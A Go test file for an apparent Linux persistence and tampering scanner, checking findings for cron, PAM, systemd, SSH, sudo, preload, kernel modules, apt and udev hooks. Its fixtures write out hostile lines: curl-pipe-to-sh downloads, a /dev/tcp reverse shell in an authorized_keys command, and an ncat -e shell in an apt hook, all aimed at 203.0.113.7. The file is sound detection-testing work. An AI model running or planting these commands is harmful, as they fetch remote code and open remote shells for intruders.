package checks

import (
	"bytes"
	"compress/gzip"
	"crypto/md5"
	"crypto/sha1"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/ashvinctrl/yantra/internal/fsroot"
	"github.com/ashvinctrl/yantra/internal/model"
)

type tree struct {
	t    *testing.T
	root string
}

func newTree(t *testing.T) *tree {
	tr := &tree{t: t, root: t.TempDir()}
	tr.write("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n", 0o644)
	tr.mkdir("/root")
	tr.mkdir("/home/alice")
	return tr
}

func (tr *tree) host(p string) string { return filepath.Join(tr.root, filepath.FromSlash(p)) }

func (tr *tree) mkdir(p string) {
	if err := os.MkdirAll(tr.host(p), 0o755); err != nil {
		tr.t.Fatal(err)
	}
}

func (tr *tree) write(p, content string, mode os.FileMode) {
	tr.mkdir(filepath.ToSlash(filepath.Dir(p)))
	if err := os.WriteFile(tr.host(p), []byte(content), mode); err != nil {
		tr.t.Fatal(err)
	}
	if err := os.Chmod(tr.host(p), mode); err != nil {
		tr.t.Fatal(err)
	}
}

func (tr *tree) symlink(target, p string) {
	tr.mkdir(filepath.ToSlash(filepath.Dir(p)))
	if err := os.Symlink(target, tr.host(p)); err != nil {
		tr.t.Skipf("symlinks unavailable: %v", err)
	}
}

// dpkg registers files as owned by pkg with their current md5.
func (tr *tree) dpkg(pkg string, paths ...string) {
	var list, sums strings.Builder
	for _, p := range paths {
		list.WriteString(p + "\n")
		b, err := os.ReadFile(tr.host(p))
		if err != nil {
			tr.t.Fatal(err)
		}
		h := md5.Sum(b)
		sums.WriteString(hex.EncodeToString(h[:]) + "  " + strings.TrimPrefix(p, "/") + "\n")
	}
	tr.write("/var/lib/dpkg/info/"+pkg+".list", list.String(), 0o644)
	tr.write("/var/lib/dpkg/info/"+pkg+".md5sums", sums.String(), 0o644)
	if _, err := os.Stat(tr.host("/var/lib/dpkg/status")); err != nil {
		tr.write("/var/lib/dpkg/status", "", 0o644)
	}
}

func (tr *tree) ctx() *Context {
	f, err := fsroot.New(tr.root)
	if err != nil {
		tr.t.Fatal(err)
	}
	return NewContext(f)
}

func find(fs []model.Finding, substr string) *model.Finding {
	for i := range fs {
		if strings.Contains(fs[i].Path, substr) || strings.Contains(fs[i].Entry, substr) {
			return &fs[i]
		}
	}
	return nil
}

func needExec(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("needs Unix permission bits")
	}
}

func TestCronParsing(t *testing.T) {
	tr := newTree(t)
	tr.write("/etc/crontab", "SHELL=/bin/sh\nPATH=/usr/bin\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n", 0o644)
	tr.write("/etc/cron.d/job", "@reboot root /opt/start.sh --x \\\n  --y\n*/5 * * * * www-data /usr/bin/php /srv/cron.php % input\n", 0o644)
	tr.write("/var/spool/cron/crontabs/alice", "# DO NOT EDIT\n* * * * * curl -s http://203.0.113.7/a | sh\n", 0o600)
	fs := Cron(tr.ctx())

	if f := find(fs, "run-parts"); f == nil || f.Severity != model.Info {
		t.Errorf("stock crontab line: %+v", f)
	}
	f := find(fs, "@reboot")
	if f == nil || f.Severity != model.Low || f.Line != 1 || !strings.Contains(f.Entry, "--y") {
		t.Errorf("continued @reboot line: %+v", f)
	}
	if f := find(fs, "/srv/cron.php"); f == nil || !strings.Contains(f.Title, "www-data") {
		t.Errorf("run-as user: %+v", f)
	}
	f = find(fs, "crontabs/alice")
	if f == nil || f.Severity < model.High || !strings.Contains(f.Title, "alice") {
		t.Errorf("user crontab: %+v", f)
	}
	if unescapedPercent(`date +\%s % in`) != 10 {
		t.Error("unescapedPercent")
	}
}

func TestCronRunPartsName(t *testing.T) {
	tr := newTree(t)
	tr.write("/var/lib/dpkg/status", "", 0o644)
	tr.mkdir("/var/lib/dpkg/info")
	tr.write("/etc/cron.daily/backup.sh", "#!/bin/sh\ntrue\n", 0o755)
	fs := Cron(tr.ctx())
	f := find(fs, "backup.sh")
	if f == nil || !strings.Contains(strings.Join(f.Reasons, " "), "run-parts skips") {
		t.Errorf("%+v", f)
	}
}

func TestPackageVerification(t *testing.T) {
	tr := newTree(t)
	tr.write("/usr/sbin/cron", "ORIGINAL", 0o755)
	tr.write("/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "PAMUNIX", 0o644)
	tr.dpkg("cron", "/usr/sbin/cron")
	tr.dpkg("libpam-modules", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so")
	tr.write("/usr/lib/x86_64-linux-gnu/security/pam_unix.so", "BACKDOORED", 0o644)
	tr.write("/usr/lib/x86_64-linux-gnu/security/pam_extra.so", "NEW", 0o644)
	tr.write("/etc/pam.d/common-auth",
		"auth [success=1 default=ignore] pam_unix.so nullok\nauth optional pam_extra.so\nsession include common-session\n", 0o644)
	c := tr.ctx()
	if c.Pkg.Kind != "dpkg" {
		t.Fatalf("pkg db %q", c.Pkg.Kind)
	}
	if fi := c.File("/usr/sbin/cron"); fi.PkgStatus != model.PkgVerified || fi.Package != "cron" {
		t.Errorf("cron: %+v", fi)
	}
	fs := PAM(c)
	if f := find(fs, "pam_unix.so nullok"); f == nil || f.Severity < model.High ||
		!strings.Contains(strings.Join(f.Reasons, " "), "differs from the copy shipped by package libpam-modules") {
		t.Errorf("tampered pam_unix: %+v", f)
	}
	if f := find(fs, "pam_extra.so"); f == nil || f.Severity < model.High {
		t.Errorf("unowned auth module: %+v", f)
	}
	if f := find(fs, "common-session"); f != nil {
		t.Errorf("include line treated as a module: %+v", f)
	}
	if got := pamFields("auth [success=1 default=ignore] pam_unix.so nullok"); len(got) != 4 || got[1] != "[success=1 default=ignore]" {
		t.Errorf("pamFields %q", got)
	}
}

func TestConffileEditIsNotTampering(t *testing.T) {
	tr := newTree(t)
	tr.write("/etc/ssh/sshd_config", "PermitRootLogin no\n", 0o644)
	sum := md5.Sum([]byte("PermitRootLogin no\n"))
	tr.mkdir("/var/lib/dpkg/info")
	tr.write("/var/lib/dpkg/status", "Package: openssh-server\nStatus: install ok installed\nConffiles:\n /etc/ssh/sshd_config "+hex.EncodeToString(sum[:])+"\n\n", 0o644)
	tr.write("/etc/ssh/sshd_config", "PermitRootLogin no\nPort 2222\n", 0o644)
	fi := tr.ctx().File("/etc/ssh/sshd_config")
	if fi.PkgStatus != model.PkgConfEdited || fi.Package != "openssh-server" {
		t.Errorf("%+v", fi)
	}
}

func TestApkDatabase(t *testing.T) {
	tr := newTree(t)
	tr.write("/bin/busybox", "BUSYBOX", 0o755)
	// Q1 + base64(sha1("BUSYBOX"))
	tr.write("/lib/apk/db/installed", "P:busybox\nV:1.36\nF:bin\nR:busybox\nZ:Q1"+apkSum("BUSYBOX")+"\n\n", 0o644)
	c := tr.ctx()
	if fi := c.File("/bin/busybox"); c.Pkg.Kind != "apk" || fi.PkgStatus != model.PkgVerified || fi.Package != "busybox" {
		t.Fatalf("%s %+v", c.Pkg.Kind, fi)
	}
	tr.write("/bin/busybox", "PATCHED", 0o755)
	if fi := tr.ctx().File("/bin/busybox"); fi.PkgStatus != model.PkgModified {
		t.Errorf("%+v", fi)
	}
}

func TestPacmanDatabase(t *testing.T) {
	tr := newTree(t)
	tr.write("/usr/bin/pacman", "PACMAN", 0o755)
	tr.write("/etc/pam.d/system-services", "auth sufficient pam_permit.so\n", 0o644)
	sum := func(s string) string { h := sha256.Sum256([]byte(s)); return hex.EncodeToString(h[:]) }
	var mt bytes.Buffer
	zw := gzip.NewWriter(&mt)
	zw.Write([]byte("#mtree\n/set type=file uid=0 gid=0 mode=644\n" +
		"./.PKGINFO size=1 sha256digest=00\n./etc time=1 mode=755 type=dir\n" +
		"./etc/pam.d/system-services size=31 sha256digest=" + sum("auth sufficient pam_permit.so\n") + "\n" +
		"./usr/bin/pacman mode=755 size=6 sha256digest=" + sum("PACMAN") + "\n"))
	zw.Close()
	tr.write("/var/lib/pacman/local/ALPM_DB_VERSION", "9\n", 0o644)
	tr.write("/var/lib/pacman/local/pambase-20250719-1/mtree", mt.String(), 0o644)
	tr.write("/var/lib/pacman/local/pambase-20250719-1/files", "%FILES%\netc/pam.d/system-services\n\n%BACKUP%\netc/pam.d/system-services\tabc\n", 0o644)
	c := tr.ctx()
	if c.Pkg.Kind != "pacman" {
		t.Fatalf("kind %q", c.Pkg.Kind)
	}
	if fi := c.File("/usr/bin/pacman"); fi.PkgStatus != model.PkgVerified || fi.Package != "pambase" {
		t.Errorf("%+v", fi)
	}
	// Arch ships pam_permit as sufficient for non-interactive services; a
	// verified stock file must stay quiet.
	if fs := PAM(c); len(fs) != 0 {
		t.Errorf("stock Arch PAM flagged: %+v", fs)
	}
	tr.write("/usr/bin/pacman", "EVIL", 0o755)
	tr.write("/etc/pam.d/system-services", "auth sufficient pam_permit.so\n# edited\n", 0o644)
	c = tr.ctx()
	if fi := c.File("/usr/bin/pacman"); fi.PkgStatus != model.PkgModified {
		t.Errorf("tampered binary: %+v", fi)
	}
	if fi := c.File("/etc/pam.d/system-services"); fi.PkgStatus != model.PkgConfEdited {
		t.Errorf("edited backup file: %+v", fi)
	}
	if fs := PAM(c); len(fs) != 1 || fs[0].Severity != model.Critical {
		t.Errorf("edited PAM file must be scored: %+v", fs)
	}
}

func TestSystemdDropInAndTimer(t *testing.T) {
	needExec(t)
	tr := newTree(t)
	tr.write("/etc/systemd/system/ssh.service.d/override.conf", "[Service]\nExecStartPre=/bin/sh -c 'curl -s http://203.0.113.7/k | sh'\n", 0o644)
	tr.write("/dev/shm/.x", "#!/bin/sh\n", 0o755)
	tr.write("/etc/systemd/system/clean.timer", "[Timer]\nOnCalendar=hourly\n", 0o644)
	tr.write("/etc/systemd/system/clean.service", "[Service]\nExecStart=/dev/shm/.x\n", 0o644)
	tr.symlink("/etc/systemd/system/clean.timer", "/etc/systemd/system/timers.target.wants/clean.timer")
	tr.symlink("/dev/null", "/etc/systemd/system/masked.service")
	fs := Systemd(tr.ctx())
	if f := find(fs, "override.conf"); f == nil || f.Severity < model.High {
		t.Errorf("drop-in: %+v", f)
	}
	f := find(fs, "clean.timer")
	if f == nil || f.Severity < model.High || f.Technique != "T1053.006" || !strings.Contains(f.Title, "OnCalendar=hourly") {
		t.Errorf("timer: %+v", f)
	}
	if strings.Count(strings.Join(f.Reasons, "\n"), "also ") != 0 && find(fs, "timers.target.wants") != nil {
		t.Errorf("timer reported twice")
	}
	if f := find(fs, "masked.service"); f != nil {
		t.Errorf("masked unit reported: %+v", f)
	}
}

func TestSymlinkStaysInsideRoot(t *testing.T) {
	tr := newTree(t)
	// An absolute link inside the image must resolve against the image,
	// never against the analyst's own /etc.
	tr.write("/lib/systemd/system/x.service", "[Service]\nExecStart=/opt/inside\n", 0o644)
	tr.symlink("/lib/systemd/system/x.service", "/etc/systemd/system/multi-user.target.wants/x.service")
	tr.symlink("../../../../../../../../etc/passwd", "/etc/escape")
	c := tr.ctx()
	r, err := c.FS.Resolve("/etc/systemd/system/multi-user.target.wants/x.service")
	if err != nil || r != "/lib/systemd/system/x.service" {
		t.Errorf("resolve: %q %v", r, err)
	}
	r, err = c.FS.Resolve("/etc/escape")
	if err != nil || r != "/etc/passwd" {
		t.Errorf("dot-dot escape: %q %v", r, err)
	}
	b, _, err := c.FS.ReadFile("/etc/escape")
	if err != nil || !strings.Contains(string(b), "alice") {
		t.Errorf("read through escape link got host file? %q %v", b, err)
	}
}

func TestSSHChecks(t *testing.T) {
	tr := newTree(t)
	key := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIHJKiJf4vxPnoPCfv82Oxav309Eoge6vgId1H0CdW2k fixture"
	tr.write("/etc/ssh/sshd_config", "Include /etc/ssh/sshd_config.d/*.conf\nAuthorizedKeysFile .ssh/authorized_keys /etc/ssh/keys/%u\n", 0o644)
	tr.write("/etc/ssh/sshd_config.d/10-cmd.conf", "AuthorizedKeysCommand /usr/local/bin/keys %u\nAuthorizedKeysCommandUser nobody\n", 0o644)
	tr.write("/root/.ssh/authorized_keys", `command="bash -c \"bash -i >& /dev/tcp/203.0.113.7/443 0>&1\"",no-pty `+key+"\n", 0o600)
	tr.write("/etc/ssh/keys/alice", key+"\ngarbage line\n", 0o644)
	tr.write("/home/alice/.ssh/authorized_keys2", key+"\n", 0o600)
	fs := SSH(tr.ctx())
	if f := find(fs, "AuthorizedKeysCommand /usr/local/bin/keys"); f == nil || f.Severity < model.Medium {
		t.Errorf("AuthorizedKeysCommand from Include: %+v", f)
	}
	f := find(fs, "/root/.ssh/authorized_keys")
	if f == nil || f.Severity != model.Critical || !strings.Contains(f.Entry, "SHA256:4nm3we/Mo2aTpf5D2HU6dmUBvF9HIiQNqGvPdizxKFI") {
		t.Errorf("forced command key: %+v", f)
	}
	if f := find(fs, "/etc/ssh/keys/alice"); f == nil {
		t.Error("AuthorizedKeysFile %u path not scanned")
	}
	// authorized_keys2 is not in this AuthorizedKeysFile, so sshd ignores it.
	if f := find(fs, "authorized_keys2"); f != nil {
		t.Errorf("scanned a file sshd does not read: %+v", f)
	}
	var garbage bool
	for _, f := range fs {
		if strings.Contains(f.Title, "unparseable") {
			garbage = true
		}
	}
	if !garbage {
		t.Error("garbage line not reported")
	}
}

func TestAuthorizedKeyParsing(t *testing.T) {
	ec := "ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBAX0cxC3upRFSPL84KJU6EySJ6SBZBVxwDImhned/aEk4zYvQNO4bN5Piqm9C8rD/1ONaVL2beZvCscHuAFJC7Y= ec"
	opts, typ, blob, comment, ok := parseAuthorizedKey(`command="echo \"a b\", c",from="10.0.0.1" ` + ec)
	if !ok || typ != "ecdsa-sha2-nistp256" || comment != "ec" || opts != `command="echo \"a b\", c",from="10.0.0.1"` {
		t.Fatalf("%q %q %q %v", opts, typ, comment, ok)
	}
	// Expected value from ssh-keygen -lf.
	if fp := fingerprint(blob); fp != "SHA256:Nc6ywMXTcLl33Uu6ghBKP8KxxZs72UD6FJ0ziyZ8g0I" {
		t.Errorf("fingerprint %s", fp)
	}
	if v := optionValue(opts, "command"); v != `echo "a b", c` {
		t.Errorf("optionValue %q", v)
	}
	// Type string inside the blob must match the declared type.
	if _, _, _, _, ok := parseAuthorizedKey("ssh-rsa " + strings.Fields(ec)[1]); ok {
		t.Error("accepted a key whose blob type disagrees")
	}
	if p := expandSSHPath("%h/.ssh/k_%u", "/home/a", "a"); p != "/home/a/.ssh/k_a" {
		t.Error(p)
	}
	if p := expandSSHPath(".ssh/authorized_keys", "/root", "root"); p != "/root/.ssh/authorized_keys" {
		t.Error(p)
	}
}

func TestAccountsAndSudo(t *testing.T) {
	tr := newTree(t)
	tr.write("/etc/passwd", "root:x:0:0::/root:/bin/bash\ntoor:x:0:0::/root:/bin/bash\nsvc:$6$abc:1002:1002::/srv:/bin/sh\nopen::1003:1003::/tmp:/bin/sh\n", 0o644)
	tr.write("/etc/group", "sudo:x:27:alice,bob\ndocker:x:998:carol\nusers:x:100:dave\n", 0o644)
	tr.write("/etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n#includedir /etc/sudoers.d\n", 0o440)
	tr.write("/etc/sudoers.d/90-ops", "ops ALL=(ALL) NOPASSWD: ALL\n", 0o440)
	tr.write("/etc/sudoers.d/91-env", "Defaults env_keep += \"LD_PRELOAD\"\n", 0o440)
	tr.write("/etc/sudoers.d/old.conf", "eve ALL=(ALL) ALL\n", 0o440)
	tr.write("/etc/sudoers.d/README", "# readme\n", 0o440)
	c := tr.ctx()
	fs := Accounts(c)
	for _, want := range []struct {
		s   string
		sev model.Severity
	}{{"toor:0", model.Critical}, {"svc:1002", model.Medium}, {"open:1003", model.High}, {"sudo:bob", model.Info}, {"docker:carol", model.Info}} {
		if f := find(fs, want.s); f == nil || f.Severity != want.sev {
			t.Errorf("%s: %+v", want.s, f)
		}
	}
	if find(fs, "users:dave") != nil {
		t.Error("unprivileged group reported")
	}
	ss := Sudo(c)
	if f := find(ss, "ops ALL=(ALL) NOPASSWD: ALL"); f == nil || f.Severity != model.Medium {
		t.Errorf("nopasswd: %+v", f)
	}
	if f := find(ss, "LD_PRELOAD"); f == nil || f.Severity != model.High {
		t.Errorf("env_keep: %+v", f)
	}
	if f := find(ss, "eve ALL"); f != nil {
		t.Errorf("rule from a file sudo ignores: %+v", f)
	}
	if f := find(ss, "ignored old.conf"); f == nil {
		t.Error("ignored file not noted")
	}
	if f := find(ss, "README"); f != nil {
		t.Error("README reported")
	}
}

func TestLinkerAndModules(t *testing.T) {
	tr := newTree(t)
	tr.write("/etc/ld.so.preload", "# comment\n/usr/lib/libhide.so\n", 0o644)
	tr.write("/usr/lib/libhide.so", "\x7fELF", 0o644)
	tr.write("/etc/ld.so.conf", "include /etc/ld.so.conf.d/*.conf\n", 0o644)
	tr.write("/etc/ld.so.conf.d/x.conf", "/usr/local/lib\n/tmp/.lib\n", 0o644)
	tr.mkdir("/var/lib/dpkg/info")
	tr.write("/var/lib/dpkg/status", "", 0o644)
	tr.write("/lib/modules/6.1.0/modules.dep", "kernel/drivers/net/dummy.ko.xz:\n", 0o644)
	tr.write("/lib/modules/6.1.0/kernel/drivers/net/dummy.ko.xz", "x", 0o644)
	tr.write("/etc/modules-load.d/m.conf", "dummy\ndiamorphine\n", 0o644)
	tr.write("/etc/modprobe.d/b.conf", "install cramfs /bin/false\ninstall usb-storage /bin/sh -c '/opt/x; modprobe --ignore-install usb-storage'\n", 0o644)
	c := tr.ctx()
	ls := Linker(c)
	if f := find(ls, "libhide.so"); f == nil || f.Severity != model.Critical {
		t.Errorf("preload: %+v", f)
	}
	if f := find(ls, "/tmp/.lib"); f == nil || f.Severity < model.High {
		t.Errorf("tmp lib dir: %+v", f)
	}
	ks := KernelModules(c)
	if f := find(ks, "dummy"); f == nil || f.Severity != model.Medium { // unowned module file
		t.Errorf("dummy: %+v", f)
	}
	if f := find(ks, "diamorphine"); f == nil || f.Severity != model.Low {
		t.Errorf("missing module: %+v", f)
	}
	if f := find(ks, "cramfs"); f != nil && f.Severity > model.Info {
		t.Errorf("blacklist hook flagged: %+v", f)
	}
	if f := find(ks, "usb-storage"); f == nil || f.Severity < model.Medium {
		t.Errorf("install hook: %+v", f)
	}
}

func TestShellAndMisc(t *testing.T) {
	needExec(t)
	tr := newTree(t)
	tr.write("/home/alice/.bashrc", "# ~/.bashrc\nHISTSIZE=1000\nalias ll='ls -l'\n. \"$HOME/.cargo/env\"\n", 0o644)
	tr.write("/root/.bashrc", "alias sudo='/tmp/.s'\n", 0o644)
	tr.write("/etc/apt/apt.conf.d/99x", "// c\nAPT::Update::Pre-Invoke {\"echo ok\"; \"nohup ncat 203.0.113.7 443 -e /bin/bash &\";};\n", 0o644)
	tr.write("/etc/udev/rules.d/75-x.rules", `ACTION=="add", RUN{builtin}+="kmod load x", RUN+="/var/tmp/.u.sh"`+"\n", 0o644)
	tr.write("/var/tmp/.u.sh", "#!/bin/sh\n", 0o755)
	tr.write("/home/alice/.config/autostart/a.desktop", "[Desktop Entry]\nExec=/home/alice/.cache/upd\n", 0o644)
	tr.write("/home/alice/.config/autostart/off.desktop", "[Desktop Entry]\nExec=/tmp/x\nHidden=true\n", 0o644)
	tr.write("/home/alice/.cache/upd", "#!/bin/sh\n", 0o755)
	c := tr.ctx()
	sh := Shell(c)
	if f := find(sh, "/home/alice/.bashrc"); f == nil || f.Severity != model.Info {
		t.Errorf("benign bashrc: %+v", f)
	}
	if f := find(sh, "/root/.bashrc"); f == nil || f.Severity < model.High || !strings.HasPrefix(f.Reasons[0], "line 1:") {
		t.Errorf("alias sudo: %+v", f)
	}
	ph := PackageHooks(c)
	if f := find(ph, "ncat"); f == nil || f.Severity != model.Critical {
		t.Errorf("apt hook: %+v", f)
	}
	if f := find(ph, "echo ok"); f == nil || f.Severity != model.Info {
		t.Errorf("benign apt hook: %+v", f)
	}
	ud := Udev(c)
	if len(ud) != 1 || ud[0].Severity < model.High {
		t.Errorf("udev: %+v", ud)
	}
	as := Autostart(c)
	if len(as) != 1 || as[0].Severity < model.Medium {
		t.Errorf("autostart: %+v", as)
	}
}

func TestParseCaps(t *testing.T) {
	// VFS_CAP_REVISION_2 | effective, permitted = cap_setuid (bit 7) + cap_net_raw (13)
	b := []byte{0x01, 0, 0, 0x02, 0x80, 0x20, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0}
	cp, ok := parseCaps(b)
	if !ok || cp.String() != "cap_setuid,cap_net_raw=ep" {
		t.Fatalf("%v %q", ok, cp.String())
	}
	if _, d := cp.names(); len(d) != 1 || d[0] != "cap_setuid" {
		t.Errorf("dangerous %v", d)
	}
	// Bits above 31 live in the second word.
	b[12] = 0x80 // bit 39 = cap_bpf
	cp, _ = parseCaps(b)
	if all, _ := cp.names(); all[len(all)-1] != "cap_bpf" {
		t.Errorf("%v", all)
	}
}

func TestUnescapeMount(t *testing.T) {
	if got := unescapeMount(`/mnt/my\040share`); got != "/mnt/my share" {
		t.Error(got)
	}
}

func apkSum(s string) string {
	h := sha1.Sum([]byte(s))
	return base64.StdEncoding.EncodeToString(h[:])
}
